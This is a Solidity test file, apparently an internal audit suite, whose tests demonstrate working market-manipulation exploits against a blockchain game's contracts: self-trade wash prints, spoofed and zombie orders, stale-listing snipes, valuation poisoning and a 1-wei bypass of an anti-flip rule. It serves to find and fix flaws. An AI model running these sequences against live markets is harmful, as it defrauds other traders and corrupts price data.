// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {GameConfig} from "../src/core/GameConfig.sol";
import {FuelToken} from "../src/core/FuelToken.sol";
import {DirectionTokens} from "../src/core/DirectionTokens.sol";
import {FleetStateMachine} from "../src/core/FleetStateMachine.sol";
import {CargoLedger} from "../src/core/CargoLedger.sol";
import {ShipHullRegistry} from "../src/core/ShipHullRegistry.sol";
import {FleetRoster} from "../src/core/FleetRoster.sol";
import {Shipyard} from "../src/core/Shipyard.sol";
import {PlanetNFT} from "../src/world/PlanetNFT.sol";
import {PlanetInfra} from "../src/world/PlanetInfra.sol";
import {PlanetDocking} from "../src/world/PlanetDocking.sol";
import {OrderbookMarket} from "../src/world/OrderbookMarket.sol";
import {PlanetMarket} from "../src/world/PlanetMarket.sol";
import {PlanetDeedNFT} from "../src/world/PlanetDeedNFT.sol";
import {PlanetDeedMarket} from "../src/world/PlanetDeedMarket.sol";
import {DeepSpaceTrade} from "../src/world/DeepSpaceTrade.sol";

/// @title Round4Blast5 — market manipulation blast (wash / self-trade / zombie listings / price prints)
/// @notice Attacker-PoC suite: every test PASSES iff the manipulation succeeds (or the guard
///         demonstrably fails to stop it). No contract changes; HEAD dd9395d.
///         Surfaces: OrderbookMarket, PlanetMarket, PlanetDeedMarket (+GameLens valuation stats),
///         Shipyard ship market, DeepSpaceTrade. Headline: NO self-trade guard exists on any
///         of the five markets, and the ship market's first-purchase binding can be consumed
///         by a 1-wei self-buy.
contract Round4Blast5Test is Test {
    GameConfig config;
    FuelToken fuel;
    DirectionTokens tokens;
    FleetStateMachine fsm;
    CargoLedger ledger;
    ShipHullRegistry hulls;
    FleetRoster roster;
    Shipyard shipyard;
    PlanetNFT planets;
    PlanetInfra infra;
    PlanetDocking docking;
    OrderbookMarket book;
    PlanetMarket pMarket;
    PlanetDeedNFT deeds;
    PlanetDeedMarket dMarket;
    DeepSpaceTrade deep;

    address treasury = makeAddr("treasury");
    address alice = makeAddr("alice"); // planet owner
    address attacker = makeAddr("attacker");
    address bob = makeAddr("bob");
    address victim = makeAddr("victim");
    address stranger = makeAddr("stranger");

    uint256 mainPlanetId; // 1
    uint256 alicePlanetId; // 2

    function setUp() public {
        vm.warp(1_700_000_000);
        config = new GameConfig();
        fuel = new FuelToken();
        tokens = new DirectionTokens();
        fsm = new FleetStateMachine();
        ledger = new CargoLedger(address(fsm), address(tokens));
        hulls = new ShipHullRegistry();
        roster = new FleetRoster(address(fsm));
        shipyard = new Shipyard(address(fsm), address(hulls), address(roster), address(ledger), address(config));
        planets = new PlanetNFT();
        infra = new PlanetInfra(address(planets));
        docking = new PlanetDocking(address(fsm), 8);
        book = new OrderbookMarket(address(fuel), address(tokens), address(infra), address(planets));
        pMarket = new PlanetMarket(address(planets), address(infra), address(fuel), address(0), address(0));
        deeds = new PlanetDeedNFT();
        dMarket = new PlanetDeedMarket(address(deeds), address(fuel));
        deep = new DeepSpaceTrade(address(fsm), address(ledger), address(fuel), address(config));

        infra.setGameConfig(address(config));
        infra.setAuthorizedMarket(address(book), true);
        infra.setMainPlanetCommFloor(0, 0);
        tokens.setOperator(address(book), true);
        tokens.setOperator(address(ledger), true);
        fuel.setMinter(address(book), true);
        fuel.setMinter(address(dMarket), true);
        fsm.setAuthorizedModule(address(docking), true);
        fsm.setAuthorizedModule(address(shipyard), true);
        fsm.setAuthorizedModule(address(deep), true);
        roster.setShipHullRegistry(address(hulls));
        roster.setCargoLedger(address(ledger));
        roster.setAuthorizedModule(address(shipyard), true);
        ledger.setFuelToken(address(fuel));
        ledger.setAuthorizedModule(address(shipyard), true);
        ledger.setAuthorizedModule(address(deep), true);
        ledger.setGameConfig(address(config));
        shipyard.setFuelToken(address(fuel));

        mainPlanetId = planets.mintPlanet(treasury, 1, 1, 1_000_000, 3);
        alicePlanetId = planets.mintPlanet(alice, 2, 1, 100_000, 3);
        shipyard.setMainPlanetId(mainPlanetId);
        vm.prank(alice);
        infra.setInfraLevel(alicePlanetId, 3); // daily quota 25_000

        address[5] memory users = [alice, attacker, bob, victim, stranger];
        for (uint256 i = 0; i < users.length; ++i) {
            fuel.mint(users[i], 100_000_000e18);
            tokens.mint(users[i], 1, 100_000);
            tokens.mint(users[i], 2, 100_000);
            tokens.mint(users[i], 4, 100_000);
            vm.startPrank(users[i]);
            fuel.approve(address(book), type(uint256).max);
            fuel.approve(address(pMarket), type(uint256).max);
            fuel.approve(address(dMarket), type(uint256).max);
            fuel.approve(address(shipyard), type(uint256).max);
            fuel.approve(address(ledger), type(uint256).max);
            fuel.approve(address(deep), type(uint256).max);
            vm.stopPrank();
        }
    }

    // ------------------------------------------------------------------
    // 1. Orderbook wash: seller == buyer == planet owner. Planet tax
    //    (15% seller snapshot + 15% buyer = 30% of gross) recycles to
    //    self; only listing fee 5 + 2% base burn leak. Fake prints at
    //    100 FUEL/unit, 3 rounds = 30_000 FUEL fake gross volume.
    // ------------------------------------------------------------------
    function test_R4B5_OrderbookSelfWashPlanetOwnerTaxRecycles() public {
        vm.prank(alice);
        infra.setPlanetTaxBps(alicePlanetId, 1_500); // max 15%

        uint256 fuelBefore = fuel.balanceOf(alice);
        uint256 tokBefore = tokens.balanceOf(alice, 1);
        for (uint256 i = 0; i < 3; ++i) {
            vm.startPrank(alice);
            uint256 oid = book.placeOrder(alicePlanetId, 1, 100, 100e18, uint64(block.number + 1000));
            book.fillOrder(oid, 100, 1_500); // self-fill: no seller!=buyer check
            vm.stopPrank();
        }
        // Per round leak = 5 listing + 2% * 10_000 base burn = 205. Tokens fully restored.
        assertEq(fuelBefore - fuel.balanceOf(alice), 3 * 205e18);
        assertEq(tokens.balanceOf(alice, 1), tokBefore);
        emit log_named_uint("fake gross volume printed (FUEL)", 3 * 10_000e18);
        emit log_named_uint("wash cost (FUEL)", fuelBefore - fuel.balanceOf(alice));
    }

    // ------------------------------------------------------------------
    // 2. Orderbook tax-bait: seller==planet owner lists at 0% tax
    //    (snapshot), hikes to 15% before fill; buyer who passes a loose
    //    maxBuyerTaxBps pays 115 for a 100 print, seller-owner nets 113.
    //    Displayed price understates extraction by 13%.
    // ------------------------------------------------------------------
    function test_R4B5_OrderbookTaxBaitHikeAfterListing() public {
        vm.prank(alice);
        uint256 oid = book.placeOrder(alicePlanetId, 1, 100, 1e18, uint64(block.number + 1000));
        vm.prank(alice);
        infra.setPlanetTaxBps(alicePlanetId, 1_500);

        uint256 aliceBefore = fuel.balanceOf(alice);
        uint256 victimBefore = fuel.balanceOf(victim);
        vm.prank(victim);
        book.fillOrder(oid, 100, 1_500);
        assertEq(victimBefore - fuel.balanceOf(victim), 115e18); // 100 gross + 15 buyer tax
        assertEq(fuel.balanceOf(alice) - aliceBefore, 113e18); // 98 seller net + 15 planet tax
    }

    // ------------------------------------------------------------------
    // 3. Orderbook spoofing / zombie asks: flat 5 FUEL listing fee for
    //    any price/amount, expiry = uint64.max accepted, cancel is
    //    unconditional (bait orders vanish before fill) and same-day
    //    cancel refunds quota, so the fake wall can churn all day.
    //    Overflow-priced order is unfillable yet stays "active".
    // ------------------------------------------------------------------
    function test_R4B5_OrderbookSpoofWallBaitCancelOverflowZombie() public {
        uint256 fuelBefore = fuel.balanceOf(attacker);
        uint256 tokBefore = tokens.balanceOf(attacker, 1);
        uint256[] memory ids = new uint256[](20);
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 20; ++i) {
            // 5 units each, absurd ascending asks, never-expiring
            ids[i] = book.placeOrder(alicePlanetId, 1, 5, (i + 1) * 1e24, type(uint64).max);
        }
        assertEq(infra.getRemainingDailyQuota(alicePlanetId, attacker), 25_000 - 100);
        for (uint256 i = 0; i < 20; ++i) book.cancelOrder(ids[i]);
        vm.stopPrank();
        // Quota fully refunded same-day, tokens back; only 20*5 listing fees burned.
        assertEq(infra.getRemainingDailyQuota(alicePlanetId, attacker), 25_000);
        assertEq(tokens.balanceOf(attacker, 1), tokBefore);
        assertEq(fuelBefore - fuel.balanceOf(attacker), 100e18);

        // Bait: cheap ask cancelled the moment a buyer comes (no fill lock / commit).
        vm.prank(attacker);
        uint256 bait = book.placeOrder(alicePlanetId, 1, 5, 1, uint64(block.number + 1000));
        vm.prank(attacker);
        book.cancelOrder(bait);
        vm.prank(victim);
        vm.expectRevert(abi.encodeWithSelector(OrderbookMarket.OrderInactiveOrExpired.selector, bait));
        book.fillOrder(bait, 5, 1_500);

        // Overflow zombie: price so large gross computation panics; order stays active
        // in the book (pollutes any off-chain book) until seller cancels.
        vm.prank(attacker);
        uint256 zombie = book.placeOrder(alicePlanetId, 1, 5, type(uint256).max / 4, type(uint64).max);
        vm.prank(victim);
        vm.expectRevert(); // arithmetic overflow in deliveredAmount * pricePerUnitFuel
        book.fillOrder(zombie, 5, 1_500);
        (,,,,,,,,, bool active,) = book.orders(zombie);
        assertTrue(active);
        vm.prank(attacker);
        book.cancelOrder(zombie);
    }

    // ------------------------------------------------------------------
    // 4. Dust-remainder zombie: partial fill leaves 4 < minOrderFill(5),
    //    remainder unfillable by anyone and unprunable until expiry;
    //    escrow locked if seller goes inactive.
    // ------------------------------------------------------------------
    function test_R4B5_OrderbookDustRemainderLockedUntilExpiry() public {
        vm.prank(bob);
        uint256 oid = book.placeOrder(alicePlanetId, 1, 9, 1e18, uint64(block.number + 5));
        vm.prank(victim);
        book.fillOrder(oid, 5, 1_500);

        vm.prank(victim);
        vm.expectRevert(abi.encodeWithSelector(OrderbookMarket.OrderAmountBelowMin.selector, 4, 5));
        book.fillOrder(oid, 4, 1_500);

        vm.prank(stranger);
        vm.expectRevert(); // OrderNotExpiredYet
        book.pruneExpiredOrder(oid);

        uint256 bobTok = tokens.balanceOf(bob, 1);
        vm.roll(block.number + 6);
        vm.prank(stranger);
        book.pruneExpiredOrder(oid);
        assertEq(tokens.balanceOf(bob, 1) - bobTok, 4);
    }

    // ------------------------------------------------------------------
    // 5. PlanetMarket wash + free churn: self-buy at 1M FUEL prints a
    //    fake PlanetSold, owner unchanged, cost = 2% burn only.
    //    List/cancel is free (no listing fee) -> price flicker at will.
    // ------------------------------------------------------------------
    function test_R4B5_PlanetMarketSelfWashAndFreeChurn() public {
        vm.startPrank(alice);
        planets.setApprovalForAll(address(pMarket), true);
        uint256 lid = pMarket.listPlanet(alicePlanetId, 1_000_000e18);
        uint256 before = fuel.balanceOf(alice);
        pMarket.buyPlanet(lid, 0); // seller == buyer
        assertEq(before - fuel.balanceOf(alice), 20_000e18); // 2% burn, 98% back to self
        assertEq(planets.ownerOf(alicePlanetId), alice);

        uint256 churnBefore = fuel.balanceOf(alice);
        for (uint256 i = 0; i < 10; ++i) {
            uint256 l = pMarket.listPlanet(alicePlanetId, (i + 1) * 123_456e18);
            pMarket.cancelPlanetListing(l);
        }
        assertEq(fuel.balanceOf(alice), churnBefore); // zero-cost price flicker
        vm.stopPrank();
    }

    // ------------------------------------------------------------------
    // 6. PlanetMarket zombie listing: no expiry field at all. Listed
    //    cheap, planet upgraded afterwards, 365 days later a sniper
    //    still executes at the stale price. buyPlanet has no
    //    maxPrice/deadline params (only min-infra guards).
    // ------------------------------------------------------------------
    function test_R4B5_PlanetMarketStaleListingSnipedAfterYear() public {
        uint256 bobPlanet = planets.mintPlanet(bob, 3, 1, 50_000, 2);
        vm.startPrank(bob);
        planets.setApprovalForAll(address(pMarket), true);
        uint256 lid = pMarket.listPlanet(bobPlanet, 100e18);
        infra.setInfraLevel(bobPlanet, 3); // planet becomes far more valuable post-listing
        vm.stopPrank();

        vm.warp(block.timestamp + 365 days);
        assertTrue(pMarket.isListingValid(lid)); // still live a year later
        vm.prank(victim);
        pMarket.buyPlanet(lid, 0, 0); // min guards cover shipyard/facilities only, not infra level
        assertEq(planets.ownerOf(bobPlanet), victim);
    }

    // ------------------------------------------------------------------
    // 7. DeedMarket valuation poisoning: getDeedValuationStats (fed to
    //    GameLens) is a naive count-weighted mean of ALL sales incl.
    //    self-washes. One 10M self-wash sets last=avg=10M; then 1-wei
    //    self-washes inflate salesCount for 1 wei each and drag avg.
    // ------------------------------------------------------------------
    function test_R4B5_DeedValuationPoisonedBySelfWash() public {
        uint256 deedId = deeds.mintDeed(attacker, 1, 100_000, 3);
        vm.startPrank(attacker);
        deeds.setApprovalForAll(address(dMarket), true);
        uint256 lid = dMarket.listDeed(deedId, 10_000_000e18);
        uint256 before = fuel.balanceOf(attacker);
        dMarket.buyDeed(lid); // self-buy
        vm.stopPrank();
        assertEq(before - fuel.balanceOf(attacker), 200_000e18); // 2% of print
        assertEq(deeds.ownerOf(deedId), attacker);
        (uint256 last, uint256 avg, uint256 count,) = dMarket.getDeedValuationStats();
        assertEq(last, 10_000_000e18);
        assertEq(avg, 10_000_000e18);
        assertEq(count, 1);

        // 9 fake sales at 1 wei: tax ceil(1*2%)=1 wei, net 0. Count x10 for 9 wei.
        uint256 before2 = fuel.balanceOf(attacker);
        for (uint256 i = 0; i < 9; ++i) {
            vm.startPrank(attacker);
            uint256 l = dMarket.listDeed(deedId, 1);
            dMarket.buyDeed(l);
            vm.stopPrank();
        }
        assertEq(before2 - fuel.balanceOf(attacker), 9);
        (last, avg, count,) = dMarket.getDeedValuationStats();
        assertEq(count, 10);
        assertEq(last, 1);
        assertEq(avg, (uint256(10_000_000e18) + 9) / 10);
        emit log_named_uint("poisoned avg after 1 huge + 9 dust washes", avg);
    }

    // ------------------------------------------------------------------
    // 8. DeedMarket zombie: custodial listing, no expiry, free churn;
    //    stale price executable 10 years later.
    // ------------------------------------------------------------------
    function test_R4B5_DeedStaleListingAndFreeChurn() public {
        uint256 deedId = deeds.mintDeed(bob, 1, 100_000, 3);
        vm.startPrank(bob);
        deeds.setApprovalForAll(address(dMarket), true);
        uint256 before = fuel.balanceOf(bob);
        for (uint256 i = 0; i < 10; ++i) {
            uint256 l = dMarket.listDeed(deedId, (i + 1) * 999e18);
            dMarket.cancelListing(l);
        }
        assertEq(fuel.balanceOf(bob), before);
        uint256 lid = dMarket.listDeed(deedId, 100e18);
        vm.stopPrank();

        vm.warp(block.timestamp + 3650 days);
        vm.prank(victim);
        dMarket.buyDeed(lid);
        assertEq(deeds.ownerOf(deedId), victim);
    }

    // ------------------------------------------------------------------
    // 9. HEADLINE — ship first-purchase binding bypass: attacker builds
    //    a ship, lists it to ITSELF at 1 wei, self-buys into its second
    //    fleet (tax = 1 wei). hasPurchasedShip flips true, so the first
    //    REAL purchase is unbound and immediately flippable/resellable,
    //    defeating the S-11g anti-flip binding for 1 wei + build cost
    //    of a sacrificial hull (which stays bound in fleet B).
    // ------------------------------------------------------------------
    function test_R4B5_ShipFirstPurchaseBoundConsumedByOneWeiSelfBuy() public {
        uint256 fA = fsm.createFleet(attacker, 1, keccak256("atkA"));
        uint256 fB = fsm.createFleet(attacker, 1, keccak256("atkB"));
        uint256 fSeller = fsm.createFleet(bob, 1, keccak256("sellerF"));
        vm.prank(attacker);
        docking.dockAtPlanet(fA, mainPlanetId, 0);
        vm.prank(attacker);
        docking.dockAtPlanet(fB, mainPlanetId, 0);
        vm.prank(bob);
        docking.dockAtPlanet(fSeller, mainPlanetId, 0);

        vm.prank(attacker);
        shipyard.buildShip(fA, 101);
        vm.prank(attacker);
        uint256 selfListing = shipyard.listShipForSale(fA, 0, 1); // 1 wei, to self

        uint256 before = fuel.balanceOf(attacker);
        vm.prank(attacker);
        (uint256 tax, bool boundFirst) = shipyard.buyListedShip(selfListing, fB);
        assertEq(tax, 1); // ceil(1 * 3%)
        assertEq(before - fuel.balanceOf(attacker), 1);
        assertTrue(boundFirst);
        assertTrue(shipyard.hasPurchasedShip(attacker));

        // First real purchase now escapes binding entirely.
        vm.prank(bob);
        shipyard.buildShip(fSeller, 101);
        vm.prank(bob);
        uint256 realListing = shipyard.listShipForSale(fSeller, 0, 1_000e18);
        vm.prank(attacker);
        (, bool boundReal) = shipyard.buyListedShip(realListing, fA);
        assertFalse(boundReal);
        assertFalse(roster.isFirstPurchaseBoundShip(fA, 0));

        // Immediately relist/flip the "first" real ship — S-11g intended this to revert.
        vm.prank(attacker);
        uint256 flip = shipyard.listShipForSale(fA, 0, 2_000e18);
        assertGt(flip, 0);
    }

    // ------------------------------------------------------------------
    // 10. Ship wash print + zombie listing: self-buy at 1M FUEL between
    //     own fleets (3% leak), listing has no expiry (executable after
    //     365 days docked), list/cancel churn is free.
    // ------------------------------------------------------------------
    function test_R4B5_ShipSelfWashPrintStaleListingFreeChurn() public {
        uint256 fA = fsm.createFleet(attacker, 1, keccak256("washA"));
        uint256 fB = fsm.createFleet(attacker, 1, keccak256("washB"));
        vm.prank(attacker);
        docking.dockAtPlanet(fA, mainPlanetId, 0);
        vm.prank(attacker);
        docking.dockAtPlanet(fB, mainPlanetId, 0);
        vm.prank(attacker);
        shipyard.buildShip(fA, 101);

        uint256 churnBefore = fuel.balanceOf(attacker);
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 5; ++i) {
            uint256 l = shipyard.listShipForSale(fA, 0, (i + 1) * 777e18);
            shipyard.cancelShipListing(l);
        }
        assertEq(fuel.balanceOf(attacker), churnBefore);
        uint256 lid = shipyard.listShipForSale(fA, 0, 1_000_000e18);
        vm.stopPrank();

        vm.warp(block.timestamp + 365 days); // no expiry: still executable
        uint256 before = fuel.balanceOf(attacker);
        vm.prank(attacker);
        (uint256 taxBurned,) = shipyard.buyListedShip(lid, fB);
        assertEq(taxBurned, 30_000e18);
        assertEq(before - fuel.balanceOf(attacker), 30_000e18); // 97% recycles to self
    }

    // ------------------------------------------------------------------
    // 11. DeepSpaceTrade: zero tax, zero price, same-owner fleets.
    //     Cargo moves A->B->A for free (wash / tax-free transfer lane
    //     vs orderbook 2%+planet tax), and cross-owner 0-price gifts
    //     settle untaxed. No escrow / cargo-balance check at offer
    //     creation -> unlimited free fake offers; expired offers stay
    //     active forever, only seller can cancel (no prune path).
    // ------------------------------------------------------------------
    function test_R4B5_DeepSpaceZeroTaxSelfTradeAndZombieOfferSpam() public {
        uint256 fA = fsm.createFleet(attacker, 42, keccak256("deepA"));
        uint256 fB = fsm.createFleet(attacker, 42, keccak256("deepB"));
        uint256 fV = fsm.createFleet(victim, 42, keccak256("deepV"));
        ledger.creditFleetCargo(fA, 2, 100);

        uint256 fuelBefore = fuel.balanceOf(attacker);
        // Self-trade both directions at price 0.
        vm.prank(attacker);
        uint256 o1 = deep.createTradeOffer(fA, fB, 2, 100, 0, uint64(block.timestamp + 1 hours));
        vm.prank(attacker);
        deep.settleTradeOffer(o1);
        assertEq(ledger.getFleetCargo(fB, 2), 100);
        vm.prank(attacker);
        uint256 o2 = deep.createTradeOffer(fB, fA, 2, 100, 0, uint64(block.timestamp + 1 hours));
        vm.prank(attacker);
        deep.settleTradeOffer(o2);
        assertEq(ledger.getFleetCargo(fA, 2), 100);
        assertEq(fuel.balanceOf(attacker), fuelBefore); // zero tax, zero fee

        // Cross-owner untaxed transfer lane.
        vm.prank(attacker);
        uint256 o3 = deep.createTradeOffer(fA, fV, 2, 50, 0, uint64(block.timestamp + 1 hours));
        vm.prank(victim);
        deep.settleTradeOffer(o3);
        assertEq(ledger.getFleetCargo(fV, 2), 50);

        // Free fake-offer spam: amount/price unchecked, no escrow, 100-year expiry.
        uint256 nextBefore = deep.nextOfferId();
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 50; ++i) {
            deep.createTradeOffer(fA, fV, 2, 1e18, 1e30, uint64(block.timestamp + 100 * 365 days));
        }
        vm.stopPrank();
        assertEq(deep.nextOfferId(), nextBefore + 50);
        assertEq(fuel.balanceOf(attacker), fuelBefore);

        // Expired zombie: settle reverts but offer stays active; buyer/stranger
        // cannot prune or cancel — only the (possibly absent) seller can.
        vm.prank(attacker);
        uint256 oExp = deep.createTradeOffer(fA, fV, 2, 1, 0, uint64(block.timestamp + 1 hours));
        vm.warp(block.timestamp + 2 hours);
        vm.prank(victim);
        vm.expectRevert(abi.encodeWithSelector(DeepSpaceTrade.OfferNotActiveOrExpired.selector, oExp));
        deep.settleTradeOffer(oExp);
        (,,,,,,,, bool active) = deep.offers(oExp);
        assertTrue(active);
        vm.prank(stranger);
        vm.expectRevert(abi.encodeWithSelector(DeepSpaceTrade.UnauthorizedFleetOwner.selector, fA));
        deep.cancelTradeOffer(oExp);
    }
}
